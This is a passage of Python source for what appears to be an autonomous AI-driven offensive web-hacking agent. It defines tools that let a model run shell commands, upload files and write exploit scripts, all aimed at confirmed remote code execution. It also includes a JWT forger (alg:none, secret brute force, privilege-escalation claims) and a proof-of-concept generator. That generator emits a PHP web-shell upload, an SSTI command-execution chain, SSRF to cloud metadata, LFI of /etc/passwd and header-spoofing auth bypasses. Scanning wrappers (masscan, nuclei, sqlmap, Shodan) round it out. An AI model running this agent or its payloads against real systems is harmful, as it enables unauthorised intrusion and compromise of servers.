                "body": {"type": "string", "description": "URL-encoded: a=1&b=2 | JSON: {\"a\":1} | Raw XML for XXE"},
                "content_type": {"type": "string", "enum": [
                    "application/x-www-form-urlencoded", "application/json",
                    "application/xml", "text/xml", "text/plain", "multipart/form-data",
                ]},
                "follow_redirects": {"type": "boolean", "default": True},
                "timeout": {"type": "integer", "default": 20, "description": "Max seconds (default 20, use 35 for blind timing)"},
            },
            "required": ["method", "url"],
        },
    },
    {
        "name": "upload_file",
        "description": (
            "Multipart file upload. Control filename/MIME/content independently for bypass testing. "
            "Include CSRF tokens and other form fields via extra_fields."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {"type": "string"},
                "field_name": {"type": "string", "description": "File input field name from form"},
                "filename": {"type": "string", "description": "Filename sent (use for extension bypass)"},
                "content": {"type": "string", "description": "File content to upload"},
                "mime_type": {"type": "string", "default": "application/octet-stream"},
                "extra_fields": {"type": "object", "additionalProperties": {"type": "string"},
                                 "description": "Additional form fields (CSRF token, description, etc.)"},
                "extra_headers": {"type": "object", "additionalProperties": {"type": "string"}},
            },
            "required": ["url", "field_name", "filename", "content"],
        },
    },
    {
        "name": "run_command",
        "description": (
            "Execute a local shell command. Use for: nmap, sqlmap, curl, whatweb, wpscan, ffuf, "
            "amass, subfinder, dig, openssl. Avoid interactive commands. Output truncated at 4000 chars."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "command": {"type": "string"},
                "timeout": {"type": "integer", "default": 60, "description": "Max seconds (default 60, max 300)"},
            },
            "required": ["command"],
        },
    },
    {
        "name": "save_finding",
        "description": (
            "Save a security finding IMMEDIATELY on discovery. "
            "CRITICAL=RCE confirmed. HIGH=direct RCE path. MEDIUM=useful for chaining. "
            "Do not wait — save as soon as discovered."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "severity": {"type": "string", "enum": ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]},
                "vuln_type": {"type": "string",
                              "description": "RCE|SQLi|LFI|RFI|SSRF|SSTI|File Upload|CMDi|Auth Bypass|XXE|Path Traversal|IDOR|Open Redirect|CORS|Default Creds|Info Disclosure"},
                "url": {"type": "string"},
                "description": {"type": "string"},
                "evidence": {"type": "string", "description": "Exact payload + response proof"},
                "rce_path": {"type": "string", "description": "Step-by-step path to RCE from this finding"},
                "next_steps": {"type": "string"},
            },
            "required": ["severity", "vuln_type", "url", "description", "evidence", "rce_path"],
        },
    },
    {
        "name": "note_context",
        "description": (
            "Update your persistent mental model of the target. Zero history token cost. "
            "Use after EVERY discovery. Your intel here is auto-injected into every API call. "
            "Categories: app_purpose, tech_stack, endpoints, users, params, attack_surface, strategy, notes. "
            "strategy values: initial_recon | upload_rce | sqli_rce | lfi_chain | ssrf_pivot | auth_bypass | cve_exploit | blind_injection"
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "category": {
                    "type": "string",
                    "enum": ["app_purpose", "tech_stack", "endpoints", "users", "params",
                             "attack_surface", "strategy", "notes"],
                },
                "value": {
                    "description": "String or array of strings",
                    "oneOf": [
                        {"type": "string"},
                        {"type": "array", "items": {"type": "string"}},
                    ],
                },
            },
            "required": ["category", "value"],
        },
    },
    {
        "name": "fingerprint",
        "description": (
            "Deep tech-stack fingerprinting. Checks headers, cookies, body patterns, error pages. "
            "Use FIRST on any new target before attacking. Returns detected technologies + DB hints."
        ),
        "input_schema": {
            "type": "object",
            "properties": {"url": {"type": "string"}},
            "required": ["url"],
        },
    },
    {
        "name": "waf_detect",
        "description": (
            "Detect WAF vendor by sending trigger payloads. Returns WAF name + specific bypass techniques. "
            "Use before SQLi/XSS/LFI attacks if you're getting unexpected 403s."
        ),
        "input_schema": {
            "type": "object",
            "properties": {"url": {"type": "string"}},
            "required": ["url"],
        },
    },
    {
        "name": "smart_fuzz",
        "description": (
            "Concurrent parameter fuzzing across multiple attack types. "
            "Compares against baseline and returns ONLY anomalies (status change, length delta, timing, error indicators). "
            "attack_types: sqli_detect | lfi_detect | ssrf_detect | ssti_detect | cmdi_detect | xxe_detect | open_redirect"
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {"type": "string"},
                "param": {"type": "string", "description": "Parameter name to fuzz"},
                "attack_types": {
                    "type": "array",
                    "items": {"type": "string", "enum": ["sqli_detect","lfi_detect","ssrf_detect","ssti_detect","cmdi_detect","xxe_detect","open_redirect"]},
                    "description": "Attack types to test simultaneously"
                },
                "method": {"type": "string", "enum": ["GET","POST"], "default": "GET"},
                "base_params": {"type": "object", "additionalProperties": {"type": "string"}, "description": "Other params to include in every request"},
                "base_headers": {"type": "object", "additionalProperties": {"type": "string"}},
            },
            "required": ["url", "param", "attack_types"],
        },
    },
    {
        "name": "jwt_attack",
        "description": (
            "Decode a JWT and attempt: alg:none bypass, HS256 weak secret brute-force, "
            "RS256→HS256 confusion, privilege escalation payload generation. "
            "Returns ready-to-use attack tokens."
        ),
        "input_schema": {
            "type": "object",
            "properties": {"token": {"type": "string", "description": "Raw JWT string (header.payload.signature)"}},
            "required": ["token"],
        },
    },
    {
        "name": "generate_poc",
        "description": (
            "Generate a working curl + Python PoC for a saved finding. "
            "Use after save_finding to produce a shareable exploit demonstrator."
        ),
        "input_schema": {
            "type": "object",
            "properties": {"finding_id": {"type": "integer", "description": "ID from save_finding result"}},
            "required": ["finding_id"],
        },
    },
    {
        "name": "write_file",
        "description": (
            "Write a file to disk — use this to create custom exploit scripts, payloads, "
            "wordlists, or PoC code that you then execute with run_command. "
            "Files ending in .py/.sh/.rb are made executable automatically."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "path": {"type": "string", "description": "Filename or absolute path. Relative paths land in the agent directory."},
                "content": {"type": "string", "description": "Full file content to write"},
                "mode": {"type": "string", "enum": ["w", "a"], "default": "w", "description": "w=overwrite, a=append"},
            },
            "required": ["path", "content"],
        },
    },
]

# ─── Tool Implementations ─────────────────────────────────────────────────────
def tool_parallel_requests(base_url, paths, headers=None, include_404=False):
    base_url = base_url.rstrip("/")
    extra = headers or {}

    def fetch(path):
        url = base_url + path
        t0 = time.time()
        try:
            r = SESSION.get(url, headers=extra, timeout=10, allow_redirects=True)
            if not include_404 and r.status_code == 404:
                return None
            elapsed = int((time.time() - t0) * 1000)
            result = {"url": url, "status": r.status_code, "length": len(r.content)}
            if elapsed > 1500:
                result["response_time_ms"] = elapsed
            h = slim_headers(dict(r.headers))
            if h:
                result["headers"] = h
            if r.status_code != 404:
                ct = r.headers.get("Content-Type", "").lower()
                if "html" in ct:
                    p = parse_html(r.text)
                    if p["title"]:    result["title"] = p["title"]
                    if p["forms"]:    result["forms"] = p["forms"]
                    if p["text"]:     result["excerpt"] = p["text"][:300]
                else:
                    result["excerpt"] = r.text[:300]
            if r.history:
                result["redirects_to"] = str(r.url)
            return result
        except Exception as e:
            return {"url": url, "error": str(e)[:80]}

    with ThreadPoolExecutor(max_workers=PARALLEL_WORKERS) as ex:
        raw = list(ex.map(fetch, paths))

    results = [r for r in raw if r is not None]

    def sort_key(r):
        s = r.get("status", 999)
        if s >= 500:       return 0  # server errors = highest interest
        if s == 200:       return 1
        if 300 <= s < 400: return 2
        if s == 403:       return 3
        if 400 <= s < 500: return 4
        return 5

    results.sort(key=sort_key)
    return {"count": len(results), "results": results}


def tool_http_request(method, url, headers=None, body=None,
                       content_type=None, follow_redirects=True, timeout=20):
    timeout = min(int(timeout), 60)
    h = {}
    if content_type:
        h["Content-Type"] = content_type
    if headers:
        h.update(headers)
    t0 = time.time()
    try:
        r = SESSION.request(method=method, url=url, headers=h, data=body,
                            allow_redirects=follow_redirects, timeout=timeout)
        return build_payload(r, t0)
    except requests.exceptions.SSLError:
        try:
            r = SESSION.request(method=method, url=url, headers=h, data=body,
                                allow_redirects=follow_redirects, timeout=timeout, verify=False)
            res = build_payload(r, t0)
            res["note"] = "SSL bypass"
            return res
        except Exception as e:
            return {"error": str(e)}
    except Exception as e:
        return {"error": str(e), "type": type(e).__name__}


def tool_upload_file(url, field_name, filename, content,
                      mime_type="application/octet-stream",
                      extra_fields=None, extra_headers=None):
    try:
        data = content.encode("utf-8", errors="replace") if isinstance(content, str) else content
        files = {field_name: (filename, data, mime_type)}
        t0 = time.time()
        r = SESSION.post(url, files=files, data=extra_fields or {},
                         headers=extra_headers or {}, allow_redirects=True, timeout=20)
        return build_payload(r, t0)
    except Exception as e:
        return {"error": str(e)}


def tool_run_command(command, timeout=60):
    timeout = min(int(timeout), 300)
    try:
        result = subprocess.run(command, shell=True, capture_output=True,
                                text=True, timeout=timeout)
        out = {"stdout": result.stdout[:CMD_LIMIT], "returncode": result.returncode}
        if result.stderr:
            out["stderr"] = result.stderr[:1500]
        return out
    except subprocess.TimeoutExpired:
        return {"error": f"Timed out after {timeout}s"}
    except Exception as e:
        return {"error": str(e)}


def tool_save_finding(severity, vuln_type, url, description, evidence,
                       rce_path, next_steps=""):
    f = {
        "id":          len(findings) + 1,
        "severity":    severity,
        "vuln_type":   vuln_type,
        "url":         url,
        "description": description,
        "evidence":    evidence[:3000],
        "rce_path":    rce_path,
        "next_steps":  next_steps,
        "timestamp":   datetime.now().isoformat(),
    }
    findings.append(f)
    col = SEV_COLOR.get(severity, "cyan")
    bar = "═" * 68
    fid = f["id"]
    log(f"\n{c(bar, col)}")
    log(c(f"  FINDING #{fid}  [{severity}]  {vuln_type}", col))
    log(f"  URL : {url}")
    log(f"  DESC: {description[:220]}")
    log(f"  RCE : {rce_path[:220]}")
    if next_steps:
        log(f"  NEXT: {next_steps[:150]}")
    log(c(bar, col))
    return {"saved": True, "finding_id": f["id"]}


def dispatch(name: str, inputs: dict):
    fn_map = {
        "parallel_requests": tool_parallel_requests,
        "http_request":      tool_http_request,
        "upload_file":       tool_upload_file,
        "run_command":       tool_run_command,
        "save_finding":      tool_save_finding,
        "note_context":      tool_note_context,
        "fingerprint":       tool_fingerprint,
        "waf_detect":        tool_waf_detect,
        "smart_fuzz":        tool_smart_fuzz,
        "jwt_attack":        tool_jwt_attack,
        "generate_poc":      tool_generate_poc,
        "write_file":        tool_write_file,
    }
    fn = fn_map.get(name)
    return fn(**inputs) if fn else {"error": f"Unknown tool: {name}"}

# ─── Smart Parameter Fuzzer ───────────────────────────────────────────────────
def _fuzz_single(url: str, param: str, payload: str, method: str,
                 base_params: dict, base_headers: dict, t0_ref: float) -> dict:
    """Send one fuzz request and return compact result."""
    params = dict(base_params or {})
    params[param] = payload
    t0 = time.time()
    try:
        if method.upper() == "POST":
            r = SESSION.post(url, data=params, headers=base_headers or {},
                             timeout=12, allow_redirects=False)
        else:
            r = SESSION.get(url, params=params, headers=base_headers or {},
                            timeout=12, allow_redirects=False)
        elapsed = int((time.time() - t0) * 1000)
        # Look for key error indicators in body
        body = r.text[:1200]
        indicators = []
        for sig, pat in [
            ("sql_error",   r"(sql syntax|mysql_fetch|pg_query|odbc|ora-\d{4}|unclosed quotation|sqlite_error)"),
            ("lfi_success", r"(root:.*:0:0|uid=\d+|nobody:.*:/sbin)"),
            ("ssti_exec",   r"\b49\b"),
            ("cmd_exec",    r"(uid=\d+\(|root@|www-data@)"),
            ("ssrf_hit",    r"(ami-id|169\.254|metadata\.google|iam/security)"),
            ("error_500",   r"(exception|traceback|stack trace|error on line)"),
        ]:
            if re.search(pat, body, re.I):
                indicators.append(sig)
        return {
            "payload":    payload,
            "status":     r.status_code,
            "length":     len(r.content),
            "time_ms":    elapsed,
            "indicators": indicators,
            "excerpt":    body[:400] if indicators or r.status_code not in (200, 301, 302, 404) else "",
        }
    except Exception as e:
        return {"payload": payload, "error": str(e)[:60]}


def tool_smart_fuzz(url: str, param: str, attack_types: list,
                    method: str = "GET", base_params: dict = None,
                    base_headers: dict = None) -> dict:
    """
    Concurrent parameter fuzzing across multiple attack types.
    Compares each result against a baseline and returns only anomalies.
    Detects: SQLi, LFI, SSRF, SSTI, CMDi, XXE, open redirect.
    """
    # Baseline with sentinel value that should never cause anomalies
    t0 = time.time()
    baseline = _fuzz_single(url, param, "RTASENT1337", method, base_params, base_headers, t0)
    b_status  = baseline.get("status", 200)
    b_length  = baseline.get("length", 0)

    # Gather all payloads for requested attack types
    tasks = []
    for atype in (attack_types if isinstance(attack_types, list) else [attack_types]):
        for payload in FUZZ_PAYLOADS.get(atype, []):
            tasks.append((atype, payload))

    hits = []
    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {
            ex.submit(_fuzz_single, url, param, p, method, base_params, base_headers, t0): (atype, p)
            for atype, p in tasks
        }
        for fut in futures:
            atype, payload = futures[fut]
            try:
                res = fut.result()
            except Exception:
                continue
            # Flag as anomaly if: status changed, length changed >15%, timing >2.5s, or indicator found
            length_delta = res.get("length", 0) - b_length
            time_ms = res.get("time_ms", 0)
            is_hit = (
                res.get("indicators") or
                res.get("status", 200) != b_status or
                (b_length > 0 and abs(length_delta) / max(b_length, 1) > 0.15) or
                time_ms > 2500
            )
            if is_hit:
                hits.append({
                    "attack_type":   atype,
                    "payload":       payload,
                    "status":        res.get("status"),
                    "length_delta":  length_delta,
                    "time_ms":       time_ms,
                    "indicators":    res.get("indicators", []),
                    "excerpt":       res.get("excerpt", ""),
                })

    # Sort: confirmed indicators first, then timing anomalies, then status changes
    hits.sort(key=lambda h: (
        -len(h.get("indicators", [])),
        -h.get("time_ms", 0),
    ))

    return {
        "url":          url,
        "param":        param,
        "method":       method,
        "baseline":     {"status": b_status, "length": b_length},
        "payloads_sent": len(tasks),
        "hits":         hits[:20],
        "confirmed":    [h for h in hits if h.get("indicators")],
    }


# ─── JWT Attacker ─────────────────────────────────────────────────────────────
def tool_jwt_attack(token: str) -> dict:
    """
    Decode a JWT, analyze claims, and attempt:
    1. alg:none bypass
    2. HS256 weak secret brute-force
    3. RS256 → HS256 algorithm confusion
    4. Privilege escalation payload generation
    """
    import hmac as _hmac
    import hashlib as _hl

    def b64pad(s):
        return s + "=" * (4 - len(s) % 4)

    try:
        parts = token.strip().split(".")
        if len(parts) != 3:
            return {"error": "Not a 3-part JWT"}

        header  = json.loads(base64.urlsafe_b64decode(b64pad(parts[0])))
        payload = json.loads(base64.urlsafe_b64decode(b64pad(parts[1])))
    except Exception as e:
        return {"error": f"Decode failed: {e}"}

    alg    = header.get("alg", "").upper()
    result = {"header": header, "payload": payload, "alg": alg, "attacks": [], "tokens": {}}

    # Attack 1: alg:none — strip signature
    none_hdr = base64.urlsafe_b64encode(
        json.dumps({"typ": "JWT", "alg": "none"}).encode()
    ).decode().rstrip("=")
    result["tokens"]["alg_none"] = f"{none_hdr}.{parts[1]}."
    result["attacks"].append("alg:none — submit tokens['alg_none'] and drop/empty the signature")

    # Attack 2: Brute-force HS256/HS384/HS512 secret
    if alg.startswith("HS"):
        digest_fn = {"HS256": _hl.sha256, "HS384": _hl.sha384, "HS512": _hl.sha512}.get(alg, _hl.sha256)
        sig_input = f"{parts[0]}.{parts[1]}".encode()
        for secret in JWT_WEAK_SECRETS:
            try:
                sig = base64.urlsafe_b64encode(
                    _hmac.new(secret.encode(), sig_input, digest_fn).digest()
                ).decode().rstrip("=")
                if sig == parts[2]:
                    result["secret_cracked"] = secret
                    result["attacks"].append(f"Secret cracked: '{secret}' — forge any payload")
                    break
            except Exception:
                continue

    # Attack 3: Algorithm confusion RS256 → HS256
    if alg == "RS256":
        rs_hdr = base64.urlsafe_b64encode(
            json.dumps({**header, "alg": "HS256"}).encode()
        ).decode().rstrip("=")
        result["tokens"]["rs_to_hs"] = f"{rs_hdr}.{parts[1]}.<sign_with_pubkey_as_secret>"
        result["attacks"].append("RS256→HS256 confusion: sign with public key as HMAC secret")

    # Attack 4: Privilege escalation — modify known privilege claims
    priv_payload = dict(payload)
    changed = []
    for k, v in priv_payload.items():
        kl = k.lower()
        if kl in ("role", "roles", "group", "groups", "scope", "privilege", "type", "user_type", "account_type"):
            priv_payload[k] = "admin"
            changed.append(f"{k}→admin")
        elif kl in ("admin", "is_admin", "isadmin", "superuser", "is_superuser"):
            priv_payload[k] = True
            changed.append(f"{k}→true")
        elif kl == "sub" and str(v).isdigit():
            priv_payload[k] = "1"
            changed.append(f"sub→1 (try user ID 1)")
        elif kl in ("exp",):
            priv_payload[k] = 9999999999
            changed.append("exp→far future")

    if changed:
        priv_b64 = base64.urlsafe_b64encode(json.dumps(priv_payload).encode()).decode().rstrip("=")
        result["tokens"]["privesc_payload_b64"] = priv_b64
        result["privesc_changes"] = changed
        result["attacks"].append(f"Privilege escalation ready: {changed}")

    # Check for sensitive data in claims
    sensitive = []
    for k, v in payload.items():
        if any(s in k.lower() for s in ("pass", "secret", "key", "token", "pwd", "hash")):
            sensitive.append(f"{k}={v}")
    if sensitive:
        result["sensitive_claims"] = sensitive
        result["attacks"].append(f"Sensitive data in claims: {sensitive}")

    return result


# ─── PoC Generator ────────────────────────────────────────────────────────────
def tool_generate_poc(finding_id: int) -> dict:
    """
    Generate a working proof-of-concept for a saved finding.
    Returns curl command, Python snippet, and remediation advice.
    """
    if not findings:
        return {"error": "No findings saved yet"}

    finding = next((f for f in findings if f["id"] == finding_id), None)
    if not finding:
        return {"error": f"Finding #{finding_id} not found"}

    vtype   = finding["vuln_type"]
    url     = finding["url"]
    evidence= finding.get("evidence", "")
    curl    = ""
    python  = ""
    remediation = ""

    if vtype in ("SQLi", "SQL Injection"):
        payload = re.search(r"payload[:\s]+([^\n]+)", evidence, re.I)
        p = payload.group(1).strip() if payload else "' OR '1'='1'--"
        curl = f"curl -sk '{url}?id={p}'"
        python = (
            "import requests\n"
            f"r = requests.get('{url}', params={{'id': \"{p}\"}}, verify=False)\n"
            "print(r.status_code, r.text[:500])"
        )
        remediation = "Use parameterized queries / prepared statements. Never concatenate user input into SQL."

    elif vtype in ("LFI", "Path Traversal"):
        payload = re.search(r"(\.\.[\./]+[^\s\"'<>]+)", evidence)
        p = payload.group(1) if payload else "../../../etc/passwd"
        param = re.search(r"\?(\w+)=", url)
        pname = param.group(1) if param else "file"
        curl = f"curl -sk '{url.split('?')[0]}?{pname}={p}'"
        python = (
            "import requests\n"
            f"r = requests.get('{url.split('?')[0]}', params={{'{pname}': '{p}'}}, verify=False)\n"
            "print(r.text[:1000])"
        )
        remediation = "Validate and whitelist file paths. Never pass user input directly to file include functions."

    elif vtype == "SSRF":
        curl = f"curl -sk '{url}' --data 'url=http://169.254.169.254/latest/meta-data/'"
        python = (
            "import requests\n"
            f"r = requests.post('{url}', data={{'url': 'http://169.254.169.254/latest/meta-data/'}}, verify=False)\n"
            "print(r.text[:1000])"
        )
        remediation = "Whitelist allowed URL schemes and destinations. Block internal IP ranges."

    elif vtype in ("SSTI", "Template Injection"):
        curl = f"curl -sk '{url}' --data 'name={{{{7*7}}}}'"
        python = (
            "import requests\n"
            f"r = requests.post('{url}', data={{'name': '{{{{config.__class__.__init__.__globals__[\"os\"].popen(\"id\").read()}}}}'}}, verify=False)\n"
            "print(r.text)"
        )
        remediation = "Never pass user input to template render() calls. Use sandboxed template environments."

    elif vtype in ("RCE", "Command Injection", "CMDi"):
        curl = f"curl -sk '{url}?cmd=id'"
        python = (
            "import requests\n"
            f"r = requests.get('{url}', params={{'cmd': 'id; ip a'}}, verify=False)\n"
            "print(r.text)"
        )
        remediation = "Never pass user input to system()/exec()/shell_exec(). Use safe APIs with argument lists."

    elif vtype in ("File Upload",):
        curl = (
            f"curl -sk '{url}' -F 'file=@shell.php;type=image/jpeg' "
            "-F 'submit=Upload'"
        )
        python = (
            "import requests\n"
            "shell = b'<?php system($_GET[\"c\"]); ?>'\n"
            f"r = requests.post('{url}', files={{'file': ('shell.php', shell, 'image/jpeg')}}, verify=False)\n"
            "print(r.text)"
        )
        remediation = "Whitelist file extensions server-side. Store uploads outside webroot. Re-validate MIME type on server."

    elif vtype in ("Auth Bypass",):
        curl = f"curl -sk -X GET '{url}' -H 'X-Forwarded-For: 127.0.0.1' -H 'X-Real-IP: 127.0.0.1'"
        python = (
            "import requests\n"
            f"r = requests.get('{url}', headers={{'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1'}}, verify=False)\n"
            "print(r.status_code, r.text[:500])"
        )
        remediation = "Never trust user-controlled headers for access control decisions."

    else:
        curl    = f"curl -sk '{url}'"
        python  = f"import requests\nr = requests.get('{url}', verify=False)\nprint(r.status_code, r.text[:500])"
        remediation = "See OWASP guidelines for this vulnerability class."

    return {
        "finding_id":   finding_id,
        "vuln_type":    vtype,
        "url":          url,
        "curl_poc":     curl,
        "python_poc":   python,
        "remediation":  remediation,
        "severity":     finding["severity"],
    }

# ─── Local Tool Runners (Zero API Cost) ──────────────────────────────────────
def _run(cmd: str, timeout: int = 120) -> str:
    """Run shell command, return stdout+stderr combined. Silent on error."""
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return (r.stdout + r.stderr).strip()
    except subprocess.TimeoutExpired:
        return f"[timeout after {timeout}s]"
    except Exception as e:
        return f"[error: {e}]"

def _run_json(cmd: str, timeout: int = 120) -> list:
    """Run command expecting JSON lines output. Returns list of dicts."""
    raw = _run(cmd, timeout)
    results = []
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("{"):
            try:
                results.append(json.loads(line))
            except Exception:
                pass
    return results

def _tmp_write(path: str, lines: list) -> str:
    """Write list of lines to a temp file. Returns the path."""
    with open(path, "w") as f:
        f.write("\n".join(lines))
    return path

def local_httpx(targets: list) -> list:
    """Probe HTTP/HTTPS via temp-file list. Returns tech/status/title per URL."""
    if not _cmd_exists("httpx") or not targets:
        return []
    tmp = _tmp_write("/tmp/_specter_httpx.txt", targets)
    cmd = (
        f"httpx -l {tmp} -silent -json "
        "-title -tech-detect -status-code -content-length "
        "-follow-redirects -threads 50 -timeout 10"
    )
    return _run_json(cmd, timeout=180)

def local_subfinder(domain: str) -> list:
    """Run subfinder for subdomain discovery."""
    if not _cmd_exists("subfinder"):
        return []
    raw = _run(f"subfinder -d {domain} -silent -timeout 30", timeout=180)
    return [s.strip() for s in raw.splitlines() if s.strip() and "." in s]

def local_amass(domain: str) -> list:
    """Run amass passive enumeration."""
    if not _cmd_exists("amass"):
        return []
    raw = _run(f"amass enum -passive -d {domain} -timeout 3", timeout=SUB_ENUM_TIMEOUT)
    return [s.strip() for s in raw.splitlines() if s.strip() and "." in s and domain in s]

def local_dnsx(subdomains: list) -> list:
    """Resolve subdomains via temp-file list. Returns only live (resolving) ones."""
    if not _cmd_exists("dnsx") or not subdomains:
        return subdomains
    tmp = _tmp_write("/tmp/_specter_dnsx.txt", subdomains)
    raw = _run(f"dnsx -l {tmp} -silent -a -resp-only", timeout=120)
    resolved = [s.strip() for s in raw.splitlines() if s.strip()]
    # Fall back to original list if dnsx returned nothing (version/flag issue)
    return resolved if resolved else subdomains

def local_ffuf(base_url: str, wordlist: str, extensions: str = "") -> list:
    """Directory/file fuzzing. Uses URL-unique output file for parallel safety."""
    if not _cmd_exists("ffuf"):
        return []
    slug     = hashlib.md5(base_url.encode()).hexdigest()[:8]
    out_file = f"/tmp/_specter_ffuf_{slug}.json"
    ext_flag = f"-e {extensions}" if extensions else ""
    cmd = (
        f"ffuf -u {base_url.rstrip('/')}/FUZZ {ext_flag} "
        f"-w {wordlist} -mc 200,201,204,301,302,307,401,403,500 "
        f"-t 40 -timeout 10 -o {out_file} -of json -s 2>/dev/null"
    )
    _run(cmd, timeout=300)
    try:
        with open(out_file) as fh:
            data = json.load(fh)
        return [
            {"url": r.get("url"), "status": r.get("status"), "length": r.get("length")}
            for r in data.get("results", [])
        ]
    except Exception:
        return []

def local_nuclei(targets: list, fast: bool = True) -> list:
    """Run nuclei via temp-file target list. Returns findings."""
    if not _cmd_exists("nuclei") or not targets:
        return []
    tmp = _tmp_write("/tmp/_specter_nuclei.txt", targets)
    templates = "-t cves/ -t exposed-panels/ -t misconfigurations/ -t default-logins/ -t exposures/"
    if not fast:
        templates += " -t technologies/"
    cmd = (
        f"nuclei -l {tmp} {templates} "
        "-severity critical,high,medium "
        "-silent -json -timeout 10 -rate-limit 50 2>/dev/null"
    )
    results = _run_json(cmd, timeout=600)
    out = []
    for r in results:
        out.append({
            "template": r.get("template-id", ""),
            "name":     r.get("info", {}).get("name", ""),
            "severity": r.get("info", {}).get("severity", ""),
            "url":      r.get("matched-at", r.get("host", "")),
            "detail":   r.get("matcher-name", r.get("extracted-results", "")),
        })
    return out

def local_whatweb(url: str) -> str:
    """Fingerprint tech stack with whatweb."""
    if not _cmd_exists("whatweb"):
        return ""
    return _run(f"whatweb --color=never -a 3 {url} 2>/dev/null", timeout=30)

def local_wafw00f(url: str) -> str:
    """Detect WAF with wafw00f."""
    if not _cmd_exists("wafw00f"):
        return ""
    return _run(f"wafw00f {url} 2>/dev/null", timeout=30)

def local_wpscan(url: str, api_token: str = "") -> str:
    """WordPress vulnerability scan."""
    if not _cmd_exists("wpscan"):
        return ""
    api = f"--api-token {api_token}" if api_token else ""
    return _run(
        f"wpscan --url {url} {api} --enumerate u,p,t --format cli "
        "--no-banner --random-agent 2>/dev/null",
        timeout=180
    )

def local_sqlmap_check(url: str, params: str = "", level: int = 1) -> str:
    """Quick sqlmap check (detection only, no exploitation)."""
    if not _cmd_exists("sqlmap"):
        return ""
    p_flag = f"-p {params}" if params else ""
    return _run(
        f"sqlmap -u '{url}' {p_flag} --level={level} --risk=1 "
        "--batch --forms --crawl=2 --output-dir=/tmp/sqlmap_out "
        "--no-logging 2>/dev/null | tail -50",
        timeout=300
    )

def local_screenshots(urls: list) -> list:
    """Take screenshots with gowitness. Returns list of saved paths."""
    if not _cmd_exists("gowitness"):
        return []
    out_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "screenshots")
    os.makedirs(out_dir, exist_ok=True)
    urls_str = "\n".join(urls)
    _run(
        f"echo '{urls_str}' | gowitness scan file - "
        f"--screenshot-path {out_dir} --disable-logging 2>/dev/null",
        timeout=180
    )
    return [os.path.join(out_dir, f) for f in os.listdir(out_dir) if f.endswith(".png")]

# ─── Masscan (replaces nmap for initial port discovery) ──────────────────────
def local_masscan(targets: list, ports: str = "1-65535", rate: int = 10000) -> dict:
    """
    Ultra-fast port scan with masscan. Falls back to nmap top-1000 if unavailable.
    Returns {host: {port: "open"}} for quick surface discovery.
    """
    if not _cmd_exists("masscan"):
        # Fallback: nmap top-1000 ports (faster than full scan)
        return local_nmap(targets, quick=True)
    hosts = " ".join(targets)
    out_file = "/tmp/masscan_out.json"
    cmd = (
        f"masscan {hosts} -p{ports} --rate={rate} "
        f"--output-format json --output-filename {out_file} 2>/dev/null"
    )
    _run(cmd, timeout=300)
    results: dict = {}
    try:
        with open(out_file) as f:
            data = json.load(f)
        for entry in data:
            ip = entry.get("ip", "")
            for port_info in entry.get("ports", []):
                port = str(port_info.get("port", ""))
                if port:
                    results.setdefault(ip, {})[port] = "open"
    except Exception:
        pass
    if not results:
        # masscan found nothing or errored — fall back to nmap
        return local_nmap(targets, quick=True)
    return results


def local_nmap(targets: list, quick: bool = True) -> dict:
    """nmap service/version scan on already-known open ports."""
    if not _cmd_exists("nmap"):
        return {"error": "nmap not available"}
    hosts = " ".join(targets)
    if quick:
        cmd = f"nmap -sV -sC --open -T4 -n -oX - {hosts}"
    else:
        cmd = f"nmap -sV -sC -p- --open -T4 -n -oX - {hosts}"
    raw = _run(cmd, timeout=300)
    results = {}
    for host_block in re.findall(r'<host>(.*?)</host>', raw, re.S):
        addr_m = re.search(r'<address addr="([^"]+)"', host_block)
        if not addr_m:
            continue
        addr = addr_m.group(1)
        ports = {}
        for port_m in re.finditer(
            r'<port protocol="[^"]*" portid="(\d+)">.*?'
            r'<state state="open".*?/>.*?'
            r'<service name="([^"]*)"[^>]*(?:product="([^"]*)")?[^>]*(?:version="([^"]*)")?',
            host_block, re.S
        ):
            portid, svc, prod, ver = port_m.groups()
            label = svc
            if prod: label += f" {prod}"
            if ver:  label += f" {ver}"
            ports[portid] = label
        results[addr] = ports
    return results or {"raw": raw[:2000]}


# ─── Shodan OSINT ─────────────────────────────────────────────────────────────
def shodan_host_lookup(ip: str) -> dict:
    """
    Look up a single IP on Shodan. Returns open ports, CVEs, banners, org, ASN.
    Requires SHODAN_API_KEY env var.
    """
    if not SHODAN_API_KEY:
        return {"error": "SHODAN_API_KEY not set — export SHODAN_API_KEY=<key>"}
    try:
        r = requests.get(
            f"https://api.shodan.io/shodan/host/{ip}",
            params={"key": SHODAN_API_KEY},
            timeout=20, verify=False,
        )
        if r.status_code != 200:
            return {"error": f"Shodan HTTP {r.status_code}: {r.text[:200]}"}
        d = r.json()
        out = {
            "ip":      ip,
            "org":     d.get("org", ""),
            "asn":     d.get("asn", ""),
            "os":      d.get("os", ""),
            "country": d.get("country_name", ""),
            "ports":   d.get("ports", []),
            "hostnames": d.get("hostnames", []),
            "vulns":   list(d.get("vulns", {}).keys()),
            "tags":    d.get("tags", []),
            "banners": [],
        }
        for item in d.get("data", [])[:10]:
            banner = {
                "port":    item.get("port"),
                "proto":   item.get("transport", "tcp"),
                "product": item.get("product", ""),
                "version": item.get("version", ""),
                "banner":  (item.get("data") or "")[:300],
                "cpe":     item.get("cpe23", []),
            }
            out["banners"].append(banner)
        return out
    except Exception as e:
        return {"error": str(e)}


def shodan_domain_search(domain: str) -> dict:
    """
    Search Shodan for hosts matching a domain (DNS + reverse DNS).
    Returns IPs, ports, and CVEs found.
    """
    if not SHODAN_API_KEY:
        return {"error": "SHODAN_API_KEY not set"}
    results = {"hosts": [], "total": 0}
    try:
        # DNS lookup via Shodan
        r = requests.get(
            f"https://api.shodan.io/dns/resolve",
            params={"hostnames": domain, "key": SHODAN_API_KEY},
            timeout=20, verify=False,
        )
        ips = list(r.json().values()) if r.status_code == 200 else []

        # Search Shodan for related hosts
        r2 = requests.get(
